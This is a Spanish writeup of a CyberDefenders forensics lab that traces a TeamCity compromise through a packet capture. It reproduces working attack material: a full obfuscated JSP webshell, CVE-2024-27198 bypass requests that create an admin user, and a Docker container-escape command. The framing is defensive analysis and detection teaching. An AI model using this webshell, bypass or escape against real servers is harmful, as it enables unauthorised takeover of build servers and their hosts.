# Writeup: JetBrains Lab (CyberDefenders — Fácil)

JetBrains Lab es un laboratorio de **Blue Team (Network Forensics)** de la plataforma **CyberDefenders** que simula la investigación de un incidente real: un servidor web (JetBrains **TeamCity**) fue explotado, el atacante subió **webshells** y obtuvo control total del sistema, usándolo como punto de lanzamiento para actividades maliciosas posteriores, incluida manipulación de datos. Se proporciona un **PCAP** del tráfico de red durante el ataque, y el objetivo es reconstruir la línea temporal, identificar el vector de entrada, las herramientas y técnicas del atacante, y determinar el alcance del compromiso.

A diferencia de los writeups de Red Team, aquí el foco está en el **análisis forense de red**: leer el PCAP, filtrar las conversaciones relevantes, extraer los artefactos del ataque y correlacionarlos con inteligencia de vulnerabilidades (CVEs) y con **MITRE ATT&CK**.

![Wireshark overview](./assets/jetbrains-wiresharks.png)

---

## Fase 1: Preparación del análisis

### 1.1 Herramientas del laboratorio

| Herramienta | Uso en este laboratorio |
|---|---|
| **Wireshark** | Análisis principal del PCAP: filtros de visualización, Follow HTTP Streams, estadísticas de endpoints, búsqueda por contenido. |
| **NetworkMiner** | Extracción pasiva de artefactos (archivos, credenciales, imágenes) de un PCAP sin necesidad de ejecutarlos. Útil para extraer el ZIP del webshell. |
| **Brim** | Análisis de PCAP sobre **Zed Lake** (formato columnar), con consultas tipo `http | where ...`. Útil para búsquedas agregadas (top IPs, top URIs). |

Wireshark es la herramienta principal. Las otras dos son complementarias: **NetworkMiner** para extraer ficheros, **Brim** para consultas agregadas y correlaciones a nivel de flujo.

### 1.2 Estrategia de análisis

Antes de abrir el PCAP, hay que plantear una **hipótesis de ataque**: el escenario indica que un servidor web fue explotado y se subieron webshells. Por tanto, los patrones esperados son:

1. **Tráfico HTTP POST** con cargas útiles que lleven extensiones ejecutables (`.zip`, `.jar`, `.jsp`, `.war`, etc.) → vector de subida de webshell.
2. **Peticiones a rutas administrativas** (`/admin/*`, `/plugins/*`, `/app/rest/*`) → explotación de endpoints privilegiados.
3. **Peticiones de comando** con parámetros tipo `cmd=`, `exec=`, `command=` → interacción con el webshell.
4. **Peticiones de reconocimiento** del servidor (`/app/rest/server`, `/version`, `/hax`, etc.) → fingerprinting.

La **primera pregunta** es siempre: **¿cuál es la IP del atacante?** A partir de ahí se filtra el resto del análisis.

---

## Fase 2: Identificación del atacante (Q1)

**Pregunta:** *Identifying the attacker's IP address helps trace the source and stop further attacks. What is the attacker's IP address?*

**Respuesta:** `23.158.56.196`

### 2.1 Enfoque A — Caza de POST sospechosos (recomendado)

El filtro de visualización de Wireshark para ver solo peticiones POST HTTP:

```
http.request.method==POST
```

**Análisis:** en un escenario de explotación web, el primer comportamiento sospechoso es un **POST no autenticado** con una carga útil (multipart, JSON, formulario) hacia un endpoint vulnerable. Al ordenar los POST por IP de origen, la IP externa que destaca es **`23.158.56.196`**.

### 2.2 Enfoque B — Estadísticas de endpoints

Filtro de visualización:

```
http
```

Luego **Estadísticas → Puntos finales → IPv4**, ordenado por número de paquetes. La IP externa con la mayor huella HTTP es la misma IP del atacante: **`23.158.56.196`**.

![Wireshark POST filter results](./assets/jetbrains-post.png)

### 2.3 Confirmación

Una vez identificada la IP, se filtra su conversación completa en Wireshark y se sigue el flujo HTTP. Al ver el primer POST hacia `/admin/pluginUpload.html` con un archivo `.zip` adjunto, se confirma que la IP es el atacante.

**Hallazgo:** la IP atacante es **`23.158.56.196`**, y la víctima es **`3.71.79.4:8111`** (JetBrains TeamCity).

---

## Fase 3: Análisis del POST de subida del webshell

### 3.1 Follow HTTP Stream

Sobre un paquete con origen `23.158.56.196`, clic derecho → **Follow** → **HTTP Stream**. Se navega hasta encontrar el endpoint `/admin/pluginUpload.html`.

**Solicitud completa:**

```http
POST /admin/pluginUpload.html HTTP/1.1
Host: 3.71.79.4:8111
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36
X-TC-CSRF-Token: fc3ace3e-ef31-42f2-9624-03405add407c
Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.cU9CU0t3RTUxMFNUUFJUOGZ2SHpEdnFXQ21j.NTIzM2ZjYmEtMWQyNi00MDM5LTliOWEtMzg3ZDYzY2VmZDJm
Content-Length: 2224
Content-Type: multipart/form-data; boundary=018dbf95280c614c179495e8463dea18

--018dbf95280c614c179495e8463dea18
Content-Disposition: form-data; name="fileName"

NSt8bHTg.zip
--018dbf95280c614c179495e8463dea18
Content-Disposition: form-data; name="file:fileToUpload"; filename="NSt8bHTg.zip"
Content-Type: application/zip

PK........bX.XW.@i............server/NSt8bHTg.jarPK........bX.X..+.p...p...!...buildServerResources/NSt8bHTg.jsp<%@ page pageEncoding="utf-8"%>
<%@ page import="java.util.Scanner" %>
<%
    String op="";
    String query = request.getParameter("cmd");
    String fileSeparator = String.valueOf(java.io.File.separatorChar);
    Boolean isWin;
    if(fileSeparator.equals("\\")){
        isWin = true;
    }else{
        isWin = false;
    }
    if (query != null) {
        ProcessBuilder pb;
        if(isWin) {
            pb = new ProcessBuilder(new String(new byte[]{99, 109, 100}), new String(new byte[]{47, 67}), query);
        }else{
            pb = new ProcessBuilder(new String(new byte[]{47, 98, 105, 110, 47, 98, 97, 115, 104}), new String(new byte[]{45, 99}), query);
        }
        Process process = pb.start();
        Scanner sc = new Scanner(process.getInputStream()).useDelimiter("\\A");
        op = sc.hasNext() ? sc.next() : op;
        sc.close();
    }
%>
<%= op %>
PK..........bX.X..+.p...p...!.................buildServerResources/NSt8bHTg.jspPK..........O.........PK........bX.X....}...}.......teamcity-plugin.xml<?xml version="1.0" encoding="UTF-8"?>
<teamcity-plugin xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:noNamespaceSchemaLocation="urn:schemas-jetbrains-com:teamcity-plugin-v1-xml">
    <info>
        <name>NSt8bHTg</name>
        <display-name>NSt8bHTg</display-name>
        <description>Carry sign especially party particular.</description>
        <version>1.0</version>
        <vendor>
            <name>Mccoy, Harrison and Whitehead</name>
            <url>https://flores-fox.com/</url>
        </vendor>
    </info>
    <deployment use-separate-classloader="true" node-responsibilities-aware="true"/>
</teamcity-plugin>PK..........bX.XW.@i..........................server/NSt8bHTg.jarPK..........bX.X....}...}.................E...teamcity-plugin.xmlPK....................
--018dbf95280c614c179495e8463dea18--
```

### 3.2 Análisis del ZIP subido

El cuerpo del POST contiene un archivo ZIP llamado **`NSt8bHTg.zip`** con la estructura típica de un **plugin de TeamCity**:

- `teamcity-plugin.xml` → descriptor del plugin (nombre `NSt8bHTg`, versión `1.0`, vendor ficticio).
- `server/NSt8bHTg.jar` → JAR del plugin.
- **`buildServerResources/NSt8bHTg.jsp`** → **webshell JSP** incrustada en el plugin.

### 3.3 Análisis del webshell JSP

La JSP lee el parámetro `cmd` de la petición, detecta si el sistema es Windows (`\` como separador de ficheros) o Linux (`/`), y ejecuta el comando con `ProcessBuilder` (`cmd /C` en Windows, `/bin/bash -c` en Linux). Devuelve el output con `<%= op %>`.

**Detalle ofuscado:** los comandos están construidos con **arrays de bytes** (`new byte[]{47, 98, 105, 110, 47, 98, 97, 115, 104}` → `/bin/bash`) para evadir firmas estáticas. Es una técnica común en webshells para pasar desapercibidas ante antivirus y reglas de detección basadas en strings.

**Hallazgo:** el atacante subió un **plugin malicioso de TeamCity** que contiene un **webshell JSP** ejecutable en el contexto del servidor. Al habilitar el plugin, TeamCity despliega el JAR y expone la JSP en `/plugins/NSt8bHTg/NSt8bHTg.jsp`.

---

## Fase 4: Versión del servidor (Q2)

**Pregunta:** *To identify potential vulnerability exploitation, what version of our web server service is running?*

**Respuesta:** `2023.11.3 (Build 147512)`

### 4.1 Petición de fingerprinting

En el tráfico del atacante se observa una petición al endpoint REST de TeamCity para obtener información del servidor:

```http
GET /hax?jsp=/app/rest/server;.jsp HTTP/1.1
Host: 3.71.79.4:8111
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...

HTTP/1.1 200
TeamCity-Node-Id: MAIN_SERVER
Cache-Control: no-store
Content-Type: application/xml;charset=ISO-8859-1
...
<?xml version="1.0" encoding="UTF-8" standalone="yes"?><server version="2023.11.3 (build 147512)" versionMajor="2023" versionMinor="11" startTime="20240630T072354+0000" currentTime="20240630T080249+0000" buildNumber="147512" buildDate="20240129T000000+0000" internalId="5e3d6164-50f8-4941-8f09-20abc3f33337" role="main_node" webUrl="http://localhost:8111" artifactsUrl="">
  <projects href="/app/rest/projects"/>
  <vcsRoots href="/app/rest/vcs-roots"/>
  <builds href="/app/rest/builds"/>
  <users href="/app/rest/users"/>
  ...
</server>
```

### 4.2 Análisis del endpoint `/hax?jsp=...;.jsp`

La URL combina dos elementos clave:

- **`/hax`** → un endpoint ficticio, inexistente en TeamCity.
- **`?jsp=/app/rest/server;.jsp`** → el parámetro `jsp` con el path REST y la extensión `.jsp` añadida al final.

Este es el patrón de explotación de **CVE-2024-27198**: al añadir `;.jsp` al path de un endpoint protegido, el servidor **omite la comprobación de autenticación** y sirve el recurso. La respuesta devuelve la versión del servidor en XML.

**Hallazgo:** la versión del servidor es **`2023.11.3 (Build 147512)`**. Identificar la versión exacta permite mapear a CVEs conocidos.

---

## Fase 5: CVE-2024-27198 — Authentication Bypass en TeamCity

**Pregunta:** *After identifying the version of our web server service, what CVE number corresponds to the vulnerability the attacker exploited?*

**Respuesta:** `CVE-2024-27198`

### 5.1 ¿Qué es TeamCity?

**TeamCity** es un servidor de **integración continua (CI)** y **entrega continua (CD)** de **JetBrains**, muy usado en pipelines de desarrollo para compilar, testear y desplegar código. Ejecuta plugins en la JVM (Java Virtual Machine) y ofrece una API REST en `/app/rest/`. Por su rol en la cadena de suministro de software, es un objetivo de **alto valor** para un atacante: comprometer TeamCity equivale a controlar las builds de una organización.

### 5.2 La vulnerabilidad

**CVE-2024-27198** es una vulnerabilidad crítica de **omisión de autenticación** (Authentication Bypass) en el **manejador de URLs de TeamCity**. Afecta a versiones anteriores a **2023.11.4** (y a versiones anteriores del canal 2022.x). El CVSS es **9.8 (Crítico)**.

**Causa raíz:** el manejador de URLs de TeamCity no valida correctamente que ciertas rutas estén protegidas cuando se accede a ellas con **parámetros de path** (semántica de `;`) o **sufijos `.jsp`**. Al añadir `;.jsp` a un path protegido, el filtro de autenticación **no reconoce la ruta** y la solicitud pasa como si fuera pública.

**Consecuencias:**

- Un atacante **no autenticado** puede acceder a **endpoints administrativos** (`/app/rest/users`, `/admin/pluginUpload.html`, etc.).
- Puede **crear usuarios administradores** (Q4), **subir plugins** (Q1–Q5), **ejecutar código** (RCE) y, en última instancia, **tomar el control total** del servidor.
- El atacante puede alcanzar cualquier endpoint REST como si fuera administrador, incluyendo la creación de usuarios con rol `SYSTEM_ADMIN`.

**Referencia oficial:** JetBrains publicó un aviso en su página de seguridad describiendo CVE-2024-27198 y su versión parcheada (**2023.11.4**). También existe **CVE-2024-27199** (path traversal) en la misma iteración de parche, pero la explotación principal en este escenario es **27198**.

### 5.3 Explotación en el tráfico

El atacante primero **crea un usuario administrador** mediante el bypass:

```http
POST /hax?jsp=/app/rest/users;.jsp HTTP/1.1
Host: 3.71.79.4:8111
Content-Type: application/json

{"username": "c91oyemw", "password": "CL5vzdwLuK", "email": "c91oyemw@example.com", "roles": {"role": [{"roleId": "SYSTEM_ADMIN", "scope": "g"}]}}
```

**Análisis:**

- **Ruta**: `/hax?jsp=/app/rest/users;.jsp` → el path del recurso REST con `;.jsp` al final. El manejador omite la autenticación.
- **Body**: JSON con un nuevo usuario **`c91oyemw`** con contraseña **`CL5vzdwLuK`**, email ficticio, y **rol `SYSTEM_ADMIN` con scope global (`g`)**.

**Hallazgo:** el atacante se crea a sí mismo un usuario **administrador** del sistema, saltándose la autenticación. A partir de aquí, todas las acciones con ese usuario son legítimas desde el punto de vista del servidor.

---

## Fase 6: Credenciales del atacante (Q4)

**Pregunta:** *What username and password did the attacker use to successfully authenticate to the TeamCity server using HTTP Basic Authentication?*

**Respuesta:** `c91oyemw:CL5vzdwLuK`

### 6.1 Credenciales creadas vía CVE-2024-27198

El usuario creado en la Fase 5 (`c91oyemw` / `CL5vzdwLuK`) tiene rol `SYSTEM_ADMIN`. El atacante lo usa a continuación para autenticarse en el panel de administración y subir el plugin malicioso.

### 6.2 Autenticación en peticiones posteriores

En la petición de subida del plugin (`/admin/pluginUpload.html`) se observa la autenticación en dos formas:

```http
X-TC-CSRF-Token: fc3ace3e-ef31-42f2-9624-03405add407c
Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.cU9CU0t3RTUxMFNUUFJUOGZ2SHpEdnFXQ21j.NTIzM2ZjYmEtMWQyNi00MDM5LTliOWEtMzg3ZDYzY2VmZDJm
```

- **`Authorization: Bearer <JWT>`** → un token de sesión de TeamCity que el atacante obtuvo tras autenticarse con `c91oyemw:CL5vzdwLuK`.
- **`X-TC-CSRF-Token`** → un token CSRF que TeamCity emite para peticiones sensibles. El atacante lo obtuvo de la sesión autenticada.

**Hallazgo:** las credenciales usadas por el atacante son **`c91oyemw:CL5vzdwLuK`**. Fueron creadas por él mismo mediante CVE-2024-27198 y luego usadas para autenticarse como administrador y subir el webshell.

---

## Fase 7: Webshell subida (Q5)

**Pregunta:** *The attacker uploaded a webshell to ensure his access to the system. What is the name of the file that the attacker uploaded?*

**Respuesta:** `NSt8bHTg.zip`

### 7.1 Identificación en `/admin/pluginUpload.html`

En la petición capturada en la Fase 3 se ve el nombre del archivo en dos lugares:

- Campo `fileName` del formulario multipart: **`NSt8bHTg.zip`**.
- Campo `file:fileToUpload` con `filename="NSt8bHTg.zip"`.

### 7.2 ¿Por qué es un ZIP y no un JSP directo?

TeamCity solo acepta **plugins** con formato de archivo `.zip` que contengan el descriptor `teamcity-plugin.xml` y el JAR con recursos. El atacante **empaqueta** la JSP dentro de un plugin legítimo para que el servidor lo acepte. Al habilitar el plugin, TeamCity **despliega el JAR** y expone la JSP en `/plugins/NSt8bHTg/NSt8bHTg.jsp`.

**Hallazgo:** el archivo subido es **`NSt8bHTg.zip`**, un plugin de TeamCity que contiene la webshell **`NSt8bHTg.jsp`**.

---

## Fase 8: Primer comando ejecutado (Q6)

**Pregunta:** *When did the attacker execute their first command via the web shell?*

**Respuesta:** `2024-06-30 08:03`

### 8.1 Petición del primer comando

En el tráfico HTTP se localiza la primera invocación al webshell:

```http
POST /plugins/NSt8bHTg/NSt8bHTg.jsp HTTP/1.1
Host: 3.71.79.4:8111
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...
X-TC-CSRF-Token: fc3ace3e-ef31-42f2-9624-03405add407c
Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.cU9CU0t3RTUxMFNUUFJUOGZ2SHpEdnFXQ21j.NTIzM2ZjYmEtMWQyNi00MDM5LTliOWEtMzg3ZDYzY2VmZDJm
Content-Type: application/x-www-form-urlencoded
Content-Length: 6

cmd=ls
```

**Respuesta (extracto):**

```http
HTTP/1.1 200
...
Date: Sun, 30 Jun 2024 08:03:57 GMT
...

append.bat
bootstrap.jar
catalina.bat
catalina.sh
catalina-tas
```

**Análisis:**

- El campo `cmd=ls` ejecuta `ls` en el servidor. La respuesta devuelve el listado de ficheros del directorio de trabajo (se ven `bootstrap.jar`, `catalina.bat`, etc., típicos del directorio de instalación de Tomcat).
- La cabecera `Date` marca el momento exacto: **`Sun, 30 Jun 2024 08:03:57 GMT`**.
- El atacante usó el JWT obtenido tras autenticarse con `c91oyemw`, y el mismo CSRF token que en la subida del plugin.

**Hallazgo:** el primer comando se ejecutó a las **08:03 UTC del 30 de junio de 2024**, pocos minutos después de habilitar el plugin malicioso.

---

## Fase 9: Manipulación de credenciales (Q7)

**Pregunta:** *The attacker tampered with a text file that contained the credentials of the admin user of the webserver. What new username and password did the attacker write in the file?*

**Respuesta:** `a1l4m:youarecompromised`

### 9.1 Filtro de búsqueda

Se filtra el tráfico que contiene el parámetro `cmd`:

```
http contains "cmd="
```

![Wireshark HTTP contains cmd= filter](./assets/jetbrains-contains.png)

### 9.2 Petición de escritura del archivo

Se localiza una petición donde el atacante escribe en `/tmp/Creds.txt`:

```http
POST /plugins/NSt8bHTg/NSt8bHTg.jsp HTTP/1.1
Host: 3.71.79.4:8111
...
cmd=bash+-c+%27echo+%22username%3Aa1l4m%2Cpassword%3Ayouarecompromised%22+%3E+%2Ftmp%2FCreds.txt%27
```

**Análisis del comando URL-decodificado:**

```bash
bash -c 'echo "username:a1l4m,password:youarecompromised" > /tmp/Creds.txt'
```

- **`echo "username:a1l4m,password:youarecompromised"`** → línea con las nuevas credenciales.
- **`> /tmp/Creds.txt`** → redirige la salida al archivo, **sobrescribiendo** su contenido. Si el archivo existía con las credenciales reales del admin, queda reemplazado.
- **`bash -c '...'`** → ejecuta el comando con bash.

### 9.3 Verificación

El atacante lee el archivo posteriormente con:

```http
POST /plugins/NSt8bHTg/NSt8bHTg.jsp HTTP/1.1
...

cmd=cat+%2Ftmp%2FCreds.txt
```

**Respuesta:**

```http
HTTP/1.1 200
...
Date: Sun, 30 Jun 2024 08:14:04 GMT
...

username:a1l4m,password:youarecompromised
```

**Hallazgo:** el atacante **manipuló** el archivo `Creds.txt` para introducir credenciales falsas (`a1l4m:youarecompromised`), **sobrescribiendo** las originales. Este es el comportamiento que enmarca la siguiente pregunta (MITRE).

---

## Fase 10: MITRE ATT&CK — Stored Data Manipulation (Q8)

**Pregunta:** *Q7 showed the attacker writing false credentials into Creds.txt. Which MITRE ATT&CK sub-technique (Data Manipulation family) describes that specific file-write action?*

**Respuesta:** `T1565.001`

### 10.1 ¿Qué es T1565.001?

**T1565 (Data Manipulation)** es una técnica de MITRE ATT&CK que describe cómo los adversarios **insertan, borran o manipulan datos en reposo** para influir en resultados externos o **esconder actividad**, amenazando la integridad de los datos.

**T1565.001 (Stored Data Manipulation)** es la sub-técnica específica para **datos almacenados en ficheros** (documentos, bases de datos, correos almacenados, formatos personalizados).

**Definición (traducida):**

> *"Los adversarios pueden insertar, eliminar o manipular datos en reposo para influir en resultados externos o esconder actividad, amenazando la integridad de los datos. Al manipular datos almacenados, los adversarios pueden intentar afectar un proceso de negocio, el entendimiento organizacional y la toma de decisiones. Los datos almacenados pueden incluir una variedad de formatos, como archivos de Office, bases de datos, correos almacenados y formatos de archivo personalizados."*

### 10.2 Por qué encaja aquí

El atacante:

1. Localiza un archivo (`/tmp/Creds.txt`) que contiene **credenciales del administrador del servidor web**.
2. **Sobrescribe** el archivo con credenciales falsas (`a1l4m:youarecompromised`).
3. Esto **manipula datos en reposo** para engañar a quien lea el archivo (posiblemente un proceso de la aplicación que lee credenciales, o un administrador que consulta el archivo). El resultado puede ser **bloqueo de acceso legítimo**, **envenenamiento de la configuración**, o **falsificación de la evidencia**.

**Análisis:** en MITRE ATT&CK, la táctica es **Impact** y la técnica es **T1565 (Data Manipulation)** con sub-técnica **T1565.001 (Stored Data Manipulation)**. Otras sub-técnicas de la familia:

- **T1565.002 (Transmitted Data Manipulation)** → manipulación de datos en tránsito (MITM).
- **T1565.003 (Runtime Data Manipulation)** → manipulación de datos en memoria de un proceso.

---

## Fase 11: Escape del contenedor vía Docker (Q9)

**Pregunta:** *Immediately after gaining a shell, the attacker executed a docker command that mounted the host filesystem and chrooted into it — providing full host access. What was that exact command?*

**Respuesta:** `docker run --rm -it -v /:/host ubuntu chroot /host`

### 11.1 Petición del comando

En el tráfico HTTP de la webshell se localiza la ejecución:

```http
POST /plugins/NSt8bHTg/NSt8bHTg.jsp HTTP/1.1
Host: 3.71.79.4:8111
...
Content-Length: 62

cmd=docker+run+--rm+-it+-v+%2F%3A%2Fhost+ubuntu+chroot+%2Fhost
```

**URL-decodificado:**

```bash
docker run --rm -it -v /:/host ubuntu chroot /host
```

### 11.2 Análisis técnico del comando

| Componente | Significado |
|---|---|
| **`docker run`** | Ejecuta un contenedor a partir de una imagen. |
| **`--rm`** | Elimina el contenedor al terminar. |
| **`-it`** | Modo interactivo con TTY (`-i` + `-t`). |
| **`-v /:/host`** | Monta el **directorio raíz del host** (`/`) dentro del contenedor en la ruta `/host`. |
| **`ubuntu`** | Imagen base de Ubuntu. |
| **`chroot /host`** | Cambia el directorio raíz del proceso al `/host` montado (que es el `/` del host). |

**Mecánica del escape:**

1. **El contenedor se ejecuta en el host** (no en el contenedor de TeamCity). El atacante primero obtiene una shell dentro del contenedor de TeamCity (vía webshell), pero **necesita escapar** al host real.
2. **`-v /:/host`** monta el filesystem raíz del **host** dentro del contenedor de Ubuntu, en la ruta `/host`. Esto requiere que el **socket de Docker** esté montado en el contenedor de TeamCity, o que el contenedor tenga acceso al daemon de Docker del host.
3. **`chroot /host`** cambia la raíz del proceso al directorio `/host`, que es el `/` del host. Desde ese momento, los binarios y rutas del host son accesibles directamente.
4. **Resultado:** el atacante obtiene una shell **en el host** con acceso completo al filesystem, procesos, configuraciones, etc. Es un **escape de contenedor** clásico cuando el daemon de Docker está accesible.

**Hallazgo:** el comando exacto es **`docker run --rm -it -v /:/host ubuntu chroot /host`**. El atacante lo usó para escapar del contenedor de TeamCity y obtener control del host, ampliando el impacto del compromiso.

---

## 📌 Conclusión

1. **Identificación del atacante** → IP `23.158.56.196` en tráfico HTTP POST hacia `3.71.79.4:8111`.
2. **Vector de entrada** → `/admin/pluginUpload.html` con un ZIP (`NSt8bHTg.zip`) que contiene un plugin malicioso con webshell JSP (`NSt8bHTg.jsp`).
3. **Fingerprinting** → el atacante consulta `/hax?jsp=/app/rest/server;.jsp` y obtiene la versión `2023.11.3 (Build 147512)`.
4. **CVE-2024-27198** → Authentication Bypass que permite acceder a endpoints administrativos sin credenciales válidas.
5. **Creación de usuario admin** → `c91oyemw:CL5vzdwLuK` con rol `SYSTEM_ADMIN` creado vía bypass.
6. **Subida del webshell** → `NSt8bHTg.zip` contiene `NSt8bHTg.jsp`, que ejecuta comandos con `ProcessBuilder`.
7. **Primer comando** → `2024-06-30 08:03` con `cmd=ls`.
8. **Manipulación de archivo** → `echo "username:a1l4m,password:youarecompromised" > /tmp/Creds.txt` (T1565.001).
9. **Escape de contenedor** → `docker run --rm -it -v /:/host ubuntu chroot /host` para acceder al host.

---

## 📚 Lecciones aprendidas

1. **TeamCity es un objetivo de alto valor en la cadena de suministro**  
   Comprometer un servidor CI/CD permite inyectar código malicioso en las builds, robar secretos de despliegue y comprometer entornos de producción. Mantenerlo actualizado y segmentado.

2. **CVE-2024-27198 es una omisión de autenticación crítica (CVSS 9.8)**  
   Un atacante no autenticado puede acceder a endpoints administrativos usando `;.jsp` en la URL. Actualizar a **2023.11.4** o superior. JetBrains publicó el aviso en su página de seguridad.

3. **El patrón `?jsp=...;.jsp` es la firma de explotación**  
   En tráfico HTTP, buscar peticiones con `;.jsp` en la query o path es un **indicador de compromiso** de TeamCity. Es un patrón reutilizable para detecciones en SIEM.

4. **Los plugins de TeamCity aceptan ZIPs con JSP**  
   Un atacante con acceso administrativo puede subir plugins que contienen **webshells** en `buildServerResources/`. Auditar los plugins instalados y restringir la subida a usuarios de confianza.

5. **Los webshells JSP ofuscan sus comandos con arrays de bytes**  
   `new byte[]{47, 98, 105, 110, 47, 98, 97, 115, 104}` es `/bin/bash`. Esta ofuscación evade firmas estáticas. Detectar por **comportamiento** (llamadas a `ProcessBuilder` con parámetros controlados) y no solo por strings.

6. **La manipulación de archivos de credenciales es T1565.001**  
   Sobrescribir `Creds.txt` con credenciales falsas es **Stored Data Manipulation**. En un SOC, monitorizar cambios en archivos de credenciales/secretos y alertar sobre modificaciones inesperadas.

7. **El escape de contenedor vía Docker es trivial con socket montado**  
   `docker run -v /:/host ubuntu chroot /host` permite acceder al host completo si el socket de Docker está disponible dentro del contenedor. En el caso de TeamCity, si se ejecuta en Docker con el socket montado (mal configurado), el escape es inmediato. Aislar el daemon de Docker y no montar el socket en contenedores de aplicación.

8. **La línea temporal reconstruida del ataque**  
   1) 08:02 — Fingerprinting de versión vía CVE-2024-27198.  
   2) 08:03 — Creación de usuario admin `c91oyemw`.  
   3) 08:03 — Subida del plugin `NSt8bHTg.zip`.  
   4) 08:03:57 — Primer comando `cmd=ls`.  
   5) 08:13:56 — Escritura de `Creds.txt` con credenciales falsas.  
   6) 08:14:04 — Lectura de `Creds.txt` para verificar.  
   7) Escape vía Docker.

9. **La reconstrucción del ataque depende de correlacionar múltiples fuentes**  
   Wireshark (filtros y Follow Streams), NetworkMiner (extracción del ZIP), Brim (agregaciones) y conocimiento de CVEs. La **línea temporal** se reconstruye con las cabeceras `Date` de las respuestas HTTP.

---

## Mapa MITRE ATT&CK

| Táctica | Técnica | ID |
|---|---|---|
| **Initial Access** | Exploit Public-Facing Application | T1190 |
| **Execution** | Command and Scripting Interpreter (Unix Shell) | T1059.004 |
| **Persistence** | Server Software Component (Web Shell) | T1505.003 |
| **Privilege Escalation** | Escape to Host | T1611 |
| **Stealth** | Obfuscated Files or Information | T1027 |
| **Discovery** | System Information Discovery | T1082 |
| **Impact** | Data Manipulation (Stored Data Manipulation) | T1565.001 |
| **Impact** | Data Manipulation (Transmitted Data Manipulation) | T1565.002 |
